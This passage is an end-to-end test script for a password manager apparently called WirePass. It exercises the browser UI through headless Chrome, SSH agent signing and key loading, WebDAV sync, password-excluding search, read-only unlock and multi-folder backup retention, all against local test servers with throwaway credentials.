            new Promise((resolve, reject) => {
              seq += 1;
              const id = seq;
              const onMsg = (ev) => {
                const msg = JSON.parse(String(ev.data));
                if (msg.id === id) {
                  ws.removeEventListener('message', onMsg);
                  if (msg.error) {
                    reject(new Error(msg.error.message));
                  } else {
                    resolve(msg.result);
                  }
                }
              };
              ws.addEventListener('message', onMsg);
              ws.send(JSON.stringify({ id, method, params }));
            });
          const evalJs = async (expression) => {
            const out = await cdp('Runtime.evaluate', {
              expression,
              returnByValue: true,
              awaitPromise: true
            });
            return out.result?.value;
          };

          for (let i = 0; i < 40; i += 1) {
            const ready = await evalJs(
              "Boolean(document.querySelector('.sidebar')) && document.body.innerText.includes('已解锁')"
            );
            if (ready) {
              break;
            }
            await waitMs(100);
          }
          await evalJs(`(() => {
            const navBtns = Array.from(document.querySelectorAll('.nav-item'));
            const allBtn = navBtns.find((b) => b.textContent && b.textContent.includes('所有条目'));
            if (allBtn) { allBtn.click(); }
          })()`);
          await waitMs(250);
          const selectedCount = await evalJs(`(() => {
            const item = document.querySelector('[data-entry-uuid]');
            if (item) { item.click(); item.focus(); }
            return document.querySelectorAll('[data-entry-uuid]').length;
          })()`);
          assert.ok(selectedCount >= 2, 'Vault must render selectable entries');
          await waitMs(250);

          const firstUuid = await evalJs(
            "document.querySelector('[data-entry-uuid].selected')?.getAttribute('data-entry-uuid')"
          );
          await evalJs(`window.dispatchEvent(new KeyboardEvent('keydown', { key: 'ArrowDown', bubbles: true, cancelable: true }))`);
          await waitMs(200);
          const secondUuid = await evalJs(
            "document.querySelector('[data-entry-uuid].selected')?.getAttribute('data-entry-uuid')"
          );
          assert.ok(secondUuid && secondUuid !== firstUuid, 'ArrowDown must advance selected entry');

          const isMacExpr = '/Mac|iPhone|iPad/i.test(navigator.platform || navigator.userAgent)';
          await evalJs(`(() => {
            const isMac = ${isMacExpr};
            const el = document.querySelector('[data-entry-uuid].selected');
            el?.focus();
            window.dispatchEvent(new KeyboardEvent('keydown', {
              key: 'c',
              metaKey: isMac,
              ctrlKey: !isMac,
              bubbles: true,
              cancelable: true
            }));
          })()`);
          await waitMs(350);
          const afterCopy = await evalJs(`({
            text: document.body.innerText,
            hasTimer: Boolean(document.querySelector('.clip-bar, .clip-progress, .status-clip'))
          })`);
          assert.ok(
            afterCopy.text.includes('已复制密码'),
            'Cmd/Ctrl+C on selected entry must default to copying password'
          );

          await evalJs(`(() => {
            const isMac = ${isMacExpr};
            window.dispatchEvent(new KeyboardEvent('keydown', {
              key: 'e',
              metaKey: isMac,
              ctrlKey: !isMac,
              bubbles: true,
              cancelable: true
            }));
          })()`);
          await waitMs(200);
          const editOpened = await evalJs("Boolean(document.getElementById('ed-title'))");
          assert.equal(editOpened, true, 'Cmd/Ctrl+E must open entry editor');

          const editorBefore = await evalJs(`(() => {
            const inputs = Array.from(document.querySelectorAll('input, textarea')).filter(
              (el) => !['checkbox', 'file', 'radio', 'range'].includes(el.type)
            );
            const allSpellcheckOff = inputs.every((el) => el.spellcheck === false);
            const beforeUrls = document.querySelectorAll('[id^="ed-url"]').length;
            document.querySelector('[data-add-url-btn]')?.click();
            return { allSpellcheckOff, inputCount: inputs.length, beforeUrls };
          })()`);
          await waitMs(120);
          const afterUrls = await evalJs("document.querySelectorAll('[id^=\"ed-url\"]').length");
          assert.equal(editorBefore.allSpellcheckOff, true, 'All rendered text inputs and textareas must disable spellcheck');
          assert.ok(editorBefore.inputCount >= 5);
          assert.equal(afterUrls, editorBefore.beforeUrls + 1, 'Add URL button must append a new URL input');

          await evalJs(`document.querySelector('[data-open-password-generator="entry-password"]')?.click()`);
          await waitMs(150);
          const pwGenBeforeCopy = await evalJs(`(() => {
            const modal = document.querySelector('[data-password-generator-modal]');
            const preview = document.getElementById('pwgen-preview-input');
            const strength = document.querySelector('[data-pwgen-strength]')?.getAttribute('data-pwgen-strength');
            const generated = preview ? preview.value : '';
            document.querySelector('[data-pwgen-copy]')?.click();
            return {
              opened: Boolean(modal),
              generated,
              generatedLen: generated.length,
              strengthScore: Number(strength || '0')
            };
          })()`);
          await waitMs(450);
          const pwGenAfterCopy = await evalJs(`(() => {
            const preview = document.getElementById('pwgen-preview-input');
            const val = preview ? preview.value : '';
            document.querySelector('[data-pwgen-apply]')?.click();
            return val;
          })()`);
          await waitMs(120);
          const appliedVal = await evalJs("document.getElementById('ed-pass')?.value || ''");
          assert.equal(pwGenBeforeCopy.opened, true, 'Password generator modal must open from editor password field');
          assert.ok(pwGenBeforeCopy.generatedLen >= 16);
          assert.ok(pwGenBeforeCopy.strengthScore >= 3);
          assert.equal(
            pwGenAfterCopy,
            pwGenBeforeCopy.generated,
            'Clicking Copy in Password Generator must not roll or regenerate password during clipboard countdown'
          );
          assert.equal(appliedVal, pwGenBeforeCopy.generated, 'Use Password must fill exact generated password');

          await evalJs(`window.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true }))`);
          await waitMs(150);
          const editClosed = await evalJs("!document.getElementById('ed-title')");
          assert.equal(editClosed, true, 'Escape must exit entry editor');

          const sidebarExpandCheck = await evalJs(`(() => {
            const btn = document.querySelector('[data-sidebar-group-uuid][aria-expanded="false"]');
            if (!btn) return { found: false };
            const id = btn.getAttribute('data-sidebar-group-uuid');
            btn.click();
            return { found: true, id };
          })()`);
          assert.equal(sidebarExpandCheck.found, true, 'Expandable parent folder must exist in sidebar');
          await waitMs(150);
          const expandedAfterFirstClick = await evalJs(
            `document.querySelector('[data-sidebar-group-uuid="${sidebarExpandCheck.id}"]')?.getAttribute('aria-expanded')`
          );
          assert.equal(expandedAfterFirstClick, 'true', 'Clicking sidebar folder must expand its children');

          await evalJs(`(() => {
            const isMac = ${isMacExpr};
            window.dispatchEvent(new KeyboardEvent('keydown', {
              key: 'f',
              metaKey: isMac,
              ctrlKey: !isMac,
              bubbles: true,
              cancelable: true
            }));
          })()`);
          await waitMs(120);
          const searchFocused = await evalJs("document.activeElement?.id === 'vault-search-input'");
          assert.equal(searchFocused, true, 'Cmd/Ctrl+F must focus vault search input');

          await evalJs(`(() => {
            const input = document.getElementById('vault-search-input');
            const setter = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set;
            setter.call(input, '云服务');
            input.dispatchEvent(new Event('input', { bubbles: true }));
          })()`);
          await waitMs(250);
          const folderSearchCheck = await evalJs(`({
            folderHit: Boolean(document.querySelector('[data-search-folder-uuid]')),
            hasFolderHeading: document.body.innerText.includes('文件夹'),
            hasClearBtn: Boolean(document.querySelector('[data-search-clear="vault"]'))
          })`);
          assert.equal(folderSearchCheck.folderHit, true, 'Search must match folders');
          assert.equal(folderSearchCheck.hasFolderHeading, true, 'Search results must clearly label Folders');
          assert.equal(folderSearchCheck.hasClearBtn, true, 'Search box must show clear X button when non-empty');

          await evalJs(`document.querySelector('[data-search-clear="vault"]')?.click()`);
          await waitMs(150);
          const clearedVal = await evalJs("document.getElementById('vault-search-input')?.value");
          assert.equal(clearedVal, '', 'Clicking search clear X button must clear query');

          await evalJs(`(() => {
            const navBtns = Array.from(document.querySelectorAll('.nav-item'));
            const allBtn = navBtns.find((b) => b.textContent && b.textContent.includes('所有条目'));
            if (allBtn) { allBtn.click(); }
          })()`);
          await waitMs(200);
          const countBeforeClone = await evalJs("document.querySelectorAll('[data-entry-uuid]').length");
          await evalJs(`(() => {
            const target = document.querySelector('[data-entry-uuid="${multiUrlCreated.uuid}"]') || document.querySelector('[data-entry-uuid]');
            const rect = target.getBoundingClientRect();
            target.dispatchEvent(new MouseEvent('contextmenu', {
              bubbles: true,
              cancelable: true,
              clientX: rect.left + 20,
              clientY: rect.top + 10
            }));
          })()`);
          await waitMs(150);
          const cloneMenuOpened = await evalJs("Boolean(document.querySelector('[data-context-action=\"clone\"]'))");
          assert.equal(cloneMenuOpened, true, 'Right-clicking an entry must open context menu with Clone');
          await evalJs(`document.querySelector('[data-context-action="clone"]')?.click()`);
          await waitMs(350);
          const cloneCheck = await evalJs(`({
            countAfter: document.querySelectorAll('[data-entry-uuid]').length,
            hasCopyTitle: document.body.innerText.includes('MultiPortal E2E - 副本'),
            hasSecondUrl: document.body.innerText.includes('https://portal-b.example.com/login')
          })`);
          assert.equal(cloneCheck.countAfter, countBeforeClone + 1, 'Cloning entry must add a new entry');
          assert.equal(cloneCheck.hasCopyTitle, true, 'Cloned entry title must appear');
          assert.equal(cloneCheck.hasSecondUrl, true, 'Cloned entry must preserve multiple URLs in detail view');

          const lockedUrl = `${uiOrigin}/?daemon=http://127.0.0.1:1&token=&lang=zh`;
          await cdp('Page.navigate', { url: lockedUrl });
          await waitMs(500);
          const initialLockedFocus = await evalJs('document.activeElement?.id || ""');
          assert.equal(
            initialLockedFocus,
            'unlock-pass',
            'Locked screen must auto-focus master password input on show'
          );
          await evalJs(`(() => {
            document.activeElement?.blur();
            window.dispatchEvent(new CustomEvent('wirepass-summon'));
          })()`);
          await waitMs(140);
          const summonLockedFocus = await evalJs('document.activeElement?.id || ""');
          assert.equal(
            summonLockedFocus,
            'unlock-pass',
            'Global summon shortcut on locked screen must focus master password input'
          );
          await evalJs(`(() => {
            document.activeElement?.blur();
            window.dispatchEvent(new CustomEvent('wirepass-window-shown'));
          })()`);
          await waitMs(140);
          const shownLockedFocus = await evalJs('document.activeElement?.id || ""');
          assert.equal(
            shownLockedFocus,
            'unlock-pass',
            'Showing window on locked screen must focus master password input'
          );
          await evalJs(`(() => {
            window.__blurCount = 0;
            window.__focusCount = 0;
            const el = document.getElementById('unlock-pass');
            el?.addEventListener('blur', () => { window.__blurCount += 1; });
            el?.addEventListener('focus', () => { window.__focusCount += 1; });
            window.dispatchEvent(new Event('blur'));
            window.dispatchEvent(new CustomEvent('wirepass-window-shown'));
          })()`);
          await waitMs(160);
          const hideReopenFocus = await evalJs(`({
            activeId: document.activeElement?.id || '',
            blurCount: window.__blurCount,
            focusCount: window.__focusCount
          })`);
          assert.equal(
            hideReopenFocus.activeId,
            'unlock-pass',
            'Hide then reopen on locked screen must re-focus master password input'
          );
          assert.ok(
            hideReopenFocus.blurCount >= 1 && hideReopenFocus.focusCount >= 1,
            'Hide then reopen must perform a fresh blur-and-focus cycle for WebKit caret rebinding'
          );
          await evalJs(`document.querySelector('[data-open-password-generator="unlock"]')?.click()`);
          await waitMs(150);
          const lockedGenCheck = await evalJs(`({
            pageOpened: Boolean(document.querySelector('[data-password-generator-page]')),
            modalOpened: Boolean(document.querySelector('[data-password-generator-modal]')),
            valueLen: (document.getElementById('pwgen-preview-input')?.value || '').length
          })`);
          assert.equal(lockedGenCheck.pageOpened, true, 'Universal password generator must switch right pane while locked');
          assert.equal(lockedGenCheck.modalOpened, false, 'Sidebar/unlock password generator must open inline without modal backdrop');
          assert.ok(lockedGenCheck.valueLen >= 16, 'Universal password generator must generate passwords while locked');

          ws.close();
          entryShortcutsVerified = true;
        } finally {
          cdpChrome.kill('SIGKILL');
          fs.rmSync(cdpProfile, { recursive: true, force: true });
        }

        return {
          corsVerified: true,
          headlessChromeDomVerified: true,
          bilingualUiVerified: true,
          setupWizardVerified: true,
          entryShortcutsVerified
        };
      }
      return { corsVerified: true, headlessChromeDomVerified: false };
    } finally {
      uiServer.closeAllConnections?.();
      uiServer.close();
    }
  });

  await scenario('Live OpenSSH Ed25519 SSH Agent socket lists & signs verified challenges', async () => {
    if (process.platform === 'win32') {
      return { skippedOnWindows: true };
    }
    const { privateKey, publicKey } = crypto.generateKeyPairSync('ed25519');
    const pkcs8 = privateKey.export({ format: 'der', type: 'pkcs8' });
    const seed32 = pkcs8.subarray(pkcs8.length - 32);

    await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'add',
        '--group',
        'AI 凭证',
        '--title',
        'E2E Deploy SSH',
        '--ssh-key-env',
        'SSH_SEED_B64'
      ],
      { SSH_SEED_B64: seed32.toString('base64') }
    );

    const writeSshStr = (buf) => {
      const len = Buffer.alloc(4);
      len.writeUInt32BE(buf.length, 0);
      return Buffer.concat([len, buf]);
    };
    const sendAgentReq = (payload) =>
      new Promise((resolve, reject) => {
        const sock = net.createConnection(sshAgentSock, () => {
          const hdr = Buffer.alloc(4);
          hdr.writeUInt32BE(payload.length, 0);
          sock.write(Buffer.concat([hdr, payload]));
        });
        const chunks = [];
        sock.on('data', (chunk) => {
          chunks.push(chunk);
          const all = Buffer.concat(chunks);
          if (all.length >= 4) {
            const need = all.readUInt32BE(0);
            if (all.length >= 4 + need) {
              sock.end();
              resolve(all.subarray(4, 4 + need));
            }
          }
        });
        sock.on('error', reject);
      });

    const idAnswer = await sendAgentReq(Buffer.from([11]));
    assert.equal(idAnswer[0], 12);
    assert.equal(idAnswer.readUInt32BE(1), 1);
    const blobLen = idAnswer.readUInt32BE(5);
    const keyBlob = idAnswer.subarray(9, 9 + blobLen);

    const challenge = Buffer.from('ssh-userauth-session-challenge-2026', 'utf8');
    const signReq = Buffer.concat([
      Buffer.from([13]),
      writeSshStr(keyBlob),
      writeSshStr(challenge),
      Buffer.alloc(4)
    ]);
    const signResp = await sendAgentReq(signReq);
    assert.equal(signResp[0], 14);
    const sigBlobLen = signResp.readUInt32BE(1);
    const sigBlob = signResp.subarray(5, 5 + sigBlobLen);
    const algoLen = sigBlob.readUInt32BE(0);
    const algo = sigBlob.subarray(4, 4 + algoLen).toString('utf8');
    assert.equal(algo, 'ssh-ed25519');
    const rawSigLen = sigBlob.readUInt32BE(4 + algoLen);
    const rawSig = sigBlob.subarray(8 + algoLen, 8 + algoLen + rawSigLen);
    assert.equal(rawSig.length, 64);

    const verified = crypto.verify(null, challenge, publicKey, rawSig);
    assert.equal(verified, true, 'Node crypto verified wire-passd Ed25519 SSH signature');
    return { sshAgentSignedAndVerified: true };
  });

  await scenario('Remote WebDAV sync (upload, auth check, up-to-date) via wirepass sync', async () => {
    let davBlob = null;
    let davVersion = 0;
    const davPort = await findFreePort();
    const davServer = http.createServer((req, res) => {
      if (req.headers.authorization !== 'Bearer dav-secret') {
        res.writeHead(401);
        res.end();
        return;
      }
      if (req.method === 'HEAD' || req.method === 'GET') {
        if (!davBlob) {
          res.writeHead(404);
          res.end();
          return;
        }
        res.writeHead(200, { ETag: `"v${davVersion}"`, 'Content-Length': String(davBlob.length) });
        res.end(req.method === 'GET' ? davBlob : undefined);
        return;
      }
      if (req.method === 'PUT') {
        const chunks = [];
        req.on('data', (c) => chunks.push(c));
        req.on('end', () => {
          davBlob = Buffer.concat(chunks);
          davVersion += 1;
          res.writeHead(201, { ETag: `"v${davVersion}"` });
          res.end();
        });
        return;
      }
      res.writeHead(405);
      res.end();
    });
    await new Promise((resolve) => davServer.listen(davPort, '127.0.0.1', resolve));

    try {
      const badProbe = await fetch(`${daemonUrl}/v1/sync/test`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${bearerToken}`
        },
        body: JSON.stringify({
          kind: 'webdav',
          url: `http://127.0.0.1:${davPort}/WirePass.kdbx`,
          bearer_token: 'wrong',
          allow_insecure_http: true
        })
      });
      assert.equal(badProbe.status, 502);

      const cfgResp = await fetch(`${daemonUrl}/v1/sync/config`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${bearerToken}`
        },
        body: JSON.stringify({
          kind: 'webdav',
          url: `http://127.0.0.1:${davPort}/WirePass.kdbx`,
          bearer_token: 'dav-secret',
          allow_insecure_http: true
        })
      });
      assert.equal(cfgResp.status, 200);

      const first = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'sync']);
      assert.equal(first.action, 'uploaded');
      assert.ok(davBlob && davBlob.length > 64);

      const second = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'sync']);
      assert.equal(second.action, 'up_to_date');

      assert.ok(
        fs.existsSync(path.join(ROOT, 'apps', 'mobile', 'ios', 'WirePass.xcodeproj', 'project.pbxproj')),
        'iOS Xcode project exists'
      );
      assert.ok(
        fs.existsSync(path.join(ROOT, 'apps', 'mobile', 'android', 'app', 'src', 'main', 'cpp', 'wirepass_jni.c')),
        'Android JNI C bridge exists'
      );
      return { uploadedBytes: davBlob.length, etag: first.etag, mobileProjectsPresent: true };
    } finally {
      davServer.closeAllConnections?.();
      davServer.close();
    }
  });

  await scenario('Full non-secret search (notes matched, password excluded) & read-only open', async () => {
    const createResp = await fetch(`${daemonUrl}/v1/entries`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        group_name: '日常网站',
        title: 'Cloud Notes Item',
        username: 'ops',
        password: 'DO_NOT_SEARCH_SECRET_XYZ',
        notes: '包含特殊关键词 樱花运维备忘',
        custom_fields: { RegionCode: 'ap-northeast-1' }
      })
    });
    assert.equal(createResp.status, 200);

    const byNoteResp = await fetch(
      `${daemonUrl}/v1/entries?q=${encodeURIComponent('樱花运维备忘')}`,
      { headers: { Authorization: `Bearer ${bearerToken}` } }
    );
    const byNote = await byNoteResp.json();
    assert.equal(byNote.length, 1);
    assert.equal(byNote[0].title, 'Cloud Notes Item');
    assert.ok(byNote[0].match_snippet.includes('樱花运维备忘'));

    const byCustomResp = await fetch(
      `${daemonUrl}/v1/entries?q=${encodeURIComponent('ap-northeast-1')}`,
      { headers: { Authorization: `Bearer ${bearerToken}` } }
    );
    const byCustom = await byCustomResp.json();
    assert.equal(byCustom.length, 1);

    const byPassResp = await fetch(
      `${daemonUrl}/v1/entries?q=${encodeURIComponent('DO_NOT_SEARCH_SECRET_XYZ')}`,
      { headers: { Authorization: `Bearer ${bearerToken}` } }
    );
    const byPass = await byPassResp.json();
    assert.equal(byPass.length, 0);

    const cliNote = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'list',
      '--search',
      '樱花运维备忘'
    ]);
    assert.equal(cliNote.length, 1);

    const oldBackup = path.join(tmpDir, 'WirePass.old.kdbx');
    if (fs.existsSync(oldBackup)) {
      fs.unlinkSync(oldBackup);
    }
    const beforeBytes = fs.readFileSync(dbPath);

    await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'lock']);
    const roUnlock = await fetch(`${daemonUrl}/v1/unlock`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        master_password: MASTER_PW,
        keyfile_path: keyfilePath,
        read_only: true
      })
    });
    assert.equal(roUnlock.status, 200);
    const roStatus = await roUnlock.json();
    assert.equal(roStatus.read_only, true);

    const roWrite = await fetch(`${daemonUrl}/v1/entries`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({ title: 'Should Be Blocked' })
    });
    assert.equal(roWrite.status, 403);
    assert.ok(Buffer.compare(fs.readFileSync(dbPath), beforeBytes) === 0);
    assert.equal(fs.existsSync(oldBackup), false);
    return { notesMatched: true, customFieldMatched: true, passwordExcluded: true, readOnlyBlocked: true };
  });

  if (process.platform !== 'win32') {
    await scenario('System SSH Agent auto-load, keep-on-lock & selective clear', async () => {
      const sshDir = path.join(tmpDir, 'ssh-e2e');
      fs.mkdirSync(sshDir, { recursive: true });
      const agentSock = path.join(sshDir, 'agent.sock');
      const userKeyPath = path.join(sshDir, 'user_id_ed25519');
      const unencKeyPath = path.join(sshDir, 'wp_unenc_ed25519');
      const encKeyPath = path.join(sshDir, 'wp_enc_ed25519');
      const encPass = 'SshKeyPass-2026!';

      await execFileAsync('ssh-keygen', ['-t', 'ed25519', '-N', '', '-C', 'existing-user-key', '-f', userKeyPath]);
      await execFileAsync('ssh-keygen', ['-t', 'ed25519', '-N', '', '-C', 'wp-unenc-key', '-f', unencKeyPath]);
      await execFileAsync('ssh-keygen', ['-t', 'ed25519', '-N', encPass, '-C', 'wp-enc-key', '-f', encKeyPath]);

      const agentProc = spawn('ssh-agent', ['-D', '-a', agentSock], { stdio: 'ignore' });
      const sshDbPath = path.join(sshDir, 'ssh-test.kdbx');
      const sshTokPath = path.join(sshDir, 'ssh-daemon.token');
      const sshPort = await findFreePort();
      const sshUrl = `http://127.0.0.1:${sshPort}`;
      let sshDaemon = null;

      try {
        for (let i = 0; i < 40; i += 1) {
          if (fs.existsSync(agentSock)) {
            break;
          }
          await new Promise((r) => setTimeout(r, 50));
        }
        assert.ok(fs.existsSync(agentSock), 'isolated ssh-agent socket did not appear');

        await execFileAsync('ssh-add', [userKeyPath], {
          env: { ...process.env, SSH_AUTH_SOCK: agentSock }
        });

        await runCli(
          ['init', sshDbPath, '--name', 'SshE2E', '--password-env', 'SSH_DB_PW', '--fast-kdf'],
          { SSH_DB_PW: MASTER_PW }
        );

        sshDaemon = spawn(
          DAEMON_BIN,
          [
            '--db',
            sshDbPath,
            '--bind',
            `127.0.0.1:${sshPort}`,
            '--token-file',
            sshTokPath,
            '--hitl',
            'auto-approve',
            '--sync-system-ssh-agent',
            '--system-ssh-agent-socket',
            agentSock
          ],
          { stdio: ['ignore', 'pipe', 'pipe'] }
        );
        await waitForFile(sshTokPath);
        const sshTok = fs.readFileSync(sshTokPath, 'utf8').trim();
        await waitForDaemon(sshUrl, sshTok);

        await runCli(
          ['--daemon', sshUrl, '--token-file', sshTokPath, 'unlock', '--password-env', 'SSH_DB_PW'],
          { SSH_DB_PW: MASTER_PW }
        );

        const unencPem = fs.readFileSync(unencKeyPath, 'utf8');
        const encPem = fs.readFileSync(encKeyPath, 'utf8');

        const add1 = await fetch(`${sshUrl}/v1/entries`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${sshTok}` },
          body: JSON.stringify({ title: 'Prod Unenc SSH', ssh_private_key: unencPem })
        });
        assert.equal(add1.status, 200);

        const add2 = await fetch(`${sshUrl}/v1/entries`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${sshTok}` },
          body: JSON.stringify({
            title: 'Prod Enc SSH',
            password: encPass,
            ssh_private_key: encPem
          })
        });
        assert.equal(add2.status, 200);

        const listAgentKeys = async () => {
          const { stdout } = await execFileAsync('ssh-add', ['-l'], {
            env: { ...process.env, SSH_AUTH_SOCK: agentSock }
          });
          return stdout.trim();
        };

        const stUnlocked = await runCli(['--daemon', sshUrl, '--token-file', sshTokPath, 'status']);
        assert.equal(stUnlocked.ssh_loaded_keys, 2);
        const loadedList = await listAgentKeys();
        assert.ok(loadedList.includes('existing-user-key'));
        assert.ok(loadedList.includes('wp-unenc-key'));
        assert.ok(loadedList.includes('wp-enc-key'));

        const keptLock = await runCli([
          '--daemon',
          sshUrl,
          '--token-file',
          sshTokPath,
          'lock',
          '--keep-ssh'
        ]);
        assert.equal(keptLock.locked, true);
        assert.equal(keptLock.ssh_loaded_keys, 2);
        const blockedEntries = await fetch(`${sshUrl}/v1/entries`, {
          headers: { Authorization: `Bearer ${sshTok}` }
        });
        assert.equal(blockedEntries.status, 423);
        const afterKeepLock = await listAgentKeys();
        assert.ok(afterKeepLock.includes('wp-unenc-key'));
        assert.ok(afterKeepLock.includes('wp-enc-key'));
        assert.ok(afterKeepLock.includes('existing-user-key'));

        const clearedWhileLocked = await runCli([
          '--daemon',
          sshUrl,
          '--token-file',
          sshTokPath,
          'ssh',
          'clear'
        ]);
        assert.equal(clearedWhileLocked.locked, true);
        assert.equal(clearedWhileLocked.ssh_loaded_keys, 0);
        const afterManualClear = await listAgentKeys();
        assert.ok(afterManualClear.includes('existing-user-key'));
        assert.ok(!afterManualClear.includes('wp-unenc-key'));
        assert.ok(!afterManualClear.includes('wp-enc-key'));

        await runCli(
          ['--daemon', sshUrl, '--token-file', sshTokPath, 'unlock', '--password-env', 'SSH_DB_PW'],
          { SSH_DB_PW: MASTER_PW }
        );
        const cfgKeep = await fetch(`${sshUrl}/v1/config`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${sshTok}` },
          body: JSON.stringify({ clear_ssh_agent_on_lock: false })
        });
        assert.equal(cfgKeep.status, 200);
        const plainLockKept = await runCli(['--daemon', sshUrl, '--token-file', sshTokPath, 'lock']);
        assert.equal(plainLockKept.locked, true);
        assert.equal(plainLockKept.ssh_loaded_keys, 2);
        assert.ok((await listAgentKeys()).includes('wp-unenc-key'));

        await runCli(
          ['--daemon', sshUrl, '--token-file', sshTokPath, 'unlock', '--password-env', 'SSH_DB_PW'],
          { SSH_DB_PW: MASTER_PW }
        );
        const cfgClear = await fetch(`${sshUrl}/v1/config`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${sshTok}` },
          body: JSON.stringify({ clear_ssh_agent_on_lock: true })
        });
        assert.equal(cfgClear.status, 200);
        const plainLockCleared = await runCli(['--daemon', sshUrl, '--token-file', sshTokPath, 'lock']);
        assert.equal(plainLockCleared.locked, true);
        assert.equal(plainLockCleared.ssh_loaded_keys, 0);
        const finalKeys = await listAgentKeys();
        assert.ok(finalKeys.includes('existing-user-key'));
        assert.ok(!finalKeys.includes('wp-unenc-key'));
        assert.ok(!finalKeys.includes('wp-enc-key'));

        return {
          unencryptedAndEncryptedLoaded: true,
          keepSshOnLockVerified: true,
          manualClearWhileLockedVerified: true,
          userKeyPreserved: true
        };
      } finally {
        if (sshDaemon) {
          sshDaemon.kill('SIGTERM');
        }
        agentProc.kill('SIGTERM');
      }
    });
  }

  await scenario('Multi-cloud backup (timestamp naming, skip unchanged, auto-on-save & retention)', async () => {
    const icloudDir = path.join(tmpDir, 'backup-icloud', 'wirepass');
    const gdriveDir = path.join(tmpDir, 'backup-gdrive', 'wirepass');
    fs.mkdirSync(icloudDir, { recursive: true });
    fs.mkdirSync(gdriveDir, { recursive: true });
    fs.writeFileSync(path.join(icloudDir, 'keep-me.txt'), 'unrelated');

    await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'lock']);
    await runCli(
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'unlock',
        '--password-env',
        'WP_MASTER',
        '--keyfile',
        keyfilePath
      ],
      { WP_MASTER: MASTER_PW }
    );

    const cfgResp = await fetch(`${daemonUrl}/v1/backups/config`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        targets: [
          { label: 'iCloud Drive', path: icloudDir, enabled: true, max_keep: 2 },
          { label: 'Google Drive', path: gdriveDir, enabled: true, max_keep: 0 }
        ],
        interval_mins: 30
      })
    });
    assert.equal(cfgResp.status, 200);
    const cfgStatus = await cfgResp.json();
    assert.equal(cfgStatus.targets.length, 2);
    assert.equal(cfgStatus.interval_mins, 30);

    const firstRun = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'backup']);
    assert.equal(firstRun.copied, 2);
    assert.equal(firstRun.unchanged, 0);
    assert.equal(firstRun.failed, 0);

    const backupRe = /^WirePass_\d{8}_\d{6}(?:_\d{2})?\.kdbx$/;
    const icloudFiles1 = fs.readdirSync(icloudDir).filter((f) => backupRe.test(f));
    const gdriveFiles1 = fs.readdirSync(gdriveDir).filter((f) => backupRe.test(f));
    assert.equal(icloudFiles1.length, 1);
    assert.equal(gdriveFiles1.length, 1);
    const srcBytes1 = fs.readFileSync(dbPath);
    assert.equal(Buffer.compare(fs.readFileSync(path.join(icloudDir, icloudFiles1[0])), srcBytes1), 0);

    const secondRun = await runCli(['--daemon', daemonUrl, '--token-file', tokenFile, 'backup']);
    assert.equal(secondRun.copied, 0);
    assert.equal(secondRun.unchanged, 2);
    assert.equal(fs.readdirSync(icloudDir).filter((f) => backupRe.test(f)).length, 1);

    const add1 = await fetch(`${daemonUrl}/v1/entries`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        group_name: '日常网站',
        title: 'Backup Trigger One',
        username: 'b1',
        password: 'backup-trigger-1'
      })
    });
    assert.equal(add1.status, 200);
    assert.equal(fs.readdirSync(icloudDir).filter((f) => backupRe.test(f)).length, 2);
    assert.equal(fs.readdirSync(gdriveDir).filter((f) => backupRe.test(f)).length, 2);

    const add2 = await fetch(`${daemonUrl}/v1/entries`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        group_name: '日常网站',
        title: 'Backup Trigger Two',
        username: 'b2',
        password: 'backup-trigger-2'
      })
    });
    assert.equal(add2.status, 200);
    assert.equal(fs.readdirSync(icloudDir).filter((f) => backupRe.test(f)).length, 2);
    assert.equal(fs.readdirSync(gdriveDir).filter((f) => backupRe.test(f)).length, 3);
    assert.ok(fs.existsSync(path.join(icloudDir, 'keep-me.txt')));

    const stResp = await fetch(`${daemonUrl}/v1/backups/status`, {
      headers: { Authorization: `Bearer ${bearerToken}` }
    });
    assert.equal(stResp.status, 200);
    const stJson = await stResp.json();
    assert.ok(stJson.last_report && stJson.last_report.copied === 2);
    assert.deepEqual(stJson.cloud_folders, []);

    const syncStResp = await fetch(`${daemonUrl}/v1/sync/status`, {
      headers: { Authorization: `Bearer ${bearerToken}` }
    });
    assert.equal(syncStResp.status, 200);
    const syncStJson = await syncStResp.json();
    assert.deepEqual(syncStJson.cloud_folders, []);

    const cloudFoldersResp = await fetch(`${daemonUrl}/v1/cloud/folders`, {
      headers: { Authorization: `Bearer ${bearerToken}` }
    });
    assert.equal(cloudFoldersResp.status, 200);
    const cloudFoldersJson = await cloudFoldersResp.json();
    assert.ok(Array.isArray(cloudFoldersJson));

    return {
      timestampNamingVerified: true,
      unchangedSkipped: true,
      autoBackupOnSaveVerified: true,
      retentionPrunedSafely: true,
      deferredCloudDiscoveryVerified: true
    };
  });

